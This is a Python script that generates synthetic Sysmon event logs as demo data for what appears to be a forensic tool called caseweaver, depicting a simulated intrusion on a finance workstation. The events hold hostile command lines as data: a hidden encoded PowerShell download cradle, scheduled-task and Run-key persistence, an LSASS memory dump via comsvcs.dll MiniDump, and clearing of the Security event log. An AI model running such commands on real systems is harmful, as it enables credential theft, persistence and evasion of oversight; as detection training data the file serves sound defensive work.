from xml.sax.saxutils import escape
NS='http://schemas.microsoft.com/win/2004/08/events/event'
G=lambda n:f"{{11111111-0000-0000-0000-{n:012d}}}"
S32="C:\\Windows\\System32"
PS=S32+"\\WindowsPowerShell\\v1.0\\powershell.exe"
WORD="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
rows=[]
def ev(eid,t,**d):
    d["UtcTime"]=f"2026-11-18 {t}"
    body="".join(f'<Data Name="{k}">{escape(str(v))}</Data>' for k,v in d.items())
    rows.append(f'<Event xmlns="{NS}"><System><EventID>{eid}</EventID><TimeCreated SystemTime="2026-11-18 {t}"/><EventRecordID>{len(rows)+1}</EventRecordID><Channel>Microsoft-Windows-Sysmon/Operational</Channel><Computer>FINANCE-07</Computer></System><EventData>{body}</EventData></Event>')
def proc(n,parent,t,image,cmd,pimage,pcmd=""):
    ev(1,t,ProcessGuid=G(n),ProcessId=4000+n,ParentProcessGuid=G(parent),Image=image,CommandLine=cmd,ParentImage=pimage,ParentCommandLine=pcmd,User="CORP\\a.khan",IntegrityLevel="Medium",CurrentDirectory="C:\\Users\\a.khan\\Documents\\")
proc(2,1,"09:02:11.000",WORD,'"WINWORD.EXE" /n "C:\\Users\\a.khan\\Downloads\\invoice-4471.docm"',"C:\\Windows\\explorer.exe")
proc(3,2,"09:02:39.000",PS,"powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",WORD)
ev(3,"09:02:42.000",ProcessGuid=G(3),Image=PS,DestinationIp="203.0.113.44",DestinationPort=443,Initiated="true",Protocol="tcp",User="CORP\\a.khan")
ev(11,"09:02:47.000",ProcessGuid=G(3),Image=PS,TargetFilename="C:\\Users\\a.khan\\AppData\\Roaming\\upd\\svchost.exe")
proc(4,3,"09:03:05.000",S32+"\\whoami.exe","whoami /all",PS)
proc(5,3,"09:03:12.000",S32+"\\net.exe",'net group "domain admins" /domain',PS)
proc(6,3,"09:04:20.000",S32+"\\schtasks.exe",'schtasks /create /sc minute /mo 30 /tn "Updater" /tr "C:\\Users\\a.khan\\AppData\\Roaming\\upd\\svchost.exe" /f',PS)
ev(13,"09:04:31.000",ProcessGuid=G(3),Image=PS,EventType="SetValue",TargetObject="HKU\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",Details="C:\\Users\\a.khan\\AppData\\Roaming\\upd\\svchost.exe")
proc(7,3,"09:06:02.000",S32+"\\rundll32.exe",S32+"\\rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Users\\Public\\l.dmp full",PS)
ev(10,"09:06:03.000",SourceProcessGUID=G(7),SourceProcessGuid=G(7),SourceImage=S32+"\\rundll32.exe",TargetImage=S32+"\\lsass.exe",GrantedAccess="0x1fffff",CallTrace="C:\\Windows\\SYSTEM32\\ntdll.dll|C:\\Windows\\System32\\comsvcs.dll")
proc(8,3,"09:08:44.000",S32+"\\wevtutil.exe","wevtutil.exe cl Security",PS)
proc(20,1,"09:10:00.000",S32+"\\notepad.exe","notepad.exe C:\\Users\\a.khan\\todo.txt","C:\\Windows\\explorer.exe")
open("src/caseweaver/data/demo.xml","w").write("<Events>\n"+"\n".join(rows)+"\n</Events>\n")
